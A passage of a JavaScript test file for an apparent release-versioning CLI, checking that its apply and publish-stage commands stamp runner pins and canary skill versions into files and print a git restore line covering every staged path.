  assert.match(applied.stdout, /runner: skills\/runner-contract\/references\/RUNNER\.md stamped/, "the stamp is reported, never silent");
  const text = fs.readFileSync(file, "utf8");
  assert.match(text, /^invocation \| bunx @gtrabanco\/agentic-workflow@1\.1\.0 <subcommand> \[args\.\.\.\]$/m, "the pin is the train version the cut planned");
  assert.doesNotMatch(text, /0\.0\.1/, "the previous pin is gone, not kept beside the new one");
});

test("apply on a tree without the pin file is a clean zero, and a re-run writes nothing", () => {
  const bare = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  const first = run(["apply", "--root", bare, "--base", "1.0.0", "--channel", "stable", "--date", "2026-11-12"]);
  assert.equal(first.status, 0, first.stderr || first.stdout);
  assert.match(first.stdout, /runner: skills\/runner-contract\/references\/RUNNER\.md already carried it/, "a project without the carrier is not a failure");

  const second = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  const file = withRunnerPin(second, "1.1.0");
  const before = fs.readFileSync(file, "utf8");
  const applied = run(["apply", "--root", second, "--base", "1.0.0", "--channel", "stable", "--date", "2026-11-12"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
  assert.equal(fs.readFileSync(file, "utf8"), before, "a pin already at the train version is a no-op");
});

test("publish-stage stages the canary pin and prints the restore that includes it", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  const file = withRunnerPin(root, "1.0.0");
  const staged = run(["publish-stage", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(staged.status, 0, staged.stderr || staged.stdout);
  const prerelease = / at (\d+\.\d+\.\d+-canary\.\d{8}\.\d+)/u.exec(staged.stderr)?.[1];
  assert.ok(prerelease, staged.stderr);
  assert.match(fs.readFileSync(file, "utf8"), new RegExp(`agentic-workflow@${prerelease.replace(/\./gu, "\\.")} `), "the staged tree cites the canary it publishes");
  assert.match(staged.stderr, new RegExp(`\\+ 1 runner pin\\(s\\)`), "the stage reports what it wrote");
  assert.match(staged.stderr, new RegExp(`at ${prerelease.replace(/\./gu, "\\.")}`), "and at the version it wrote");

  const planned = run(["plan", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(planned.status, 0, planned.stderr || planned.stdout);
  assert.match(planned.stdout, /git checkout -- packages\/\*\/package\.json packages\/pi-agentic-workflow\/projection-manifest\.json skills\/runner-contract\/references\/RUNNER\.md/, "the restore the cut prints covers the staged pin and the rebound digest beside it");
});

// Issue #710 S2/S4: the restore the stage prints is the operator's and the publish
// job's copy of the same fact. A skill stamped by the stage but missing from the
// restore line would be committed as a prerelease — the stamp would bound the
// cut in code and leak into the repository in practice.
test("the restore publish-stage prints covers the skill stamps it just wrote", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  withRunnerPin(root, "1.0.0");
  const staged = run(["publish-stage", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(staged.status, 0, staged.stderr || staged.stdout);
  const canary = "1.0.0-canary.20261112.1";
  assert.match(fs.readFileSync(path.join(root, "skills/alpha/SKILL.md"), "utf8"), new RegExp(`^version: ${canary.replace(/\./gu, "\\.")}$`, "m"), "the skill is stamped before the restore is printed");
  assert.match(staged.stderr, /\+ 2 skill frontmatter\(s\)/u, "the stage reports the third family it wrote");
  const planned = run(["plan", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(planned.status, 0, planned.stderr || planned.stdout);
  assert.match(planned.stdout, /git checkout -- packages\/\*\/package\.json packages\/pi-agentic-workflow\/projection-manifest\.json skills\/runner-contract\/references\/RUNNER\.md skills\/\*\/SKILL\.md/, "the restore names every path the stage wrote — versions, the rebound digest, the pin and the stamps");
});
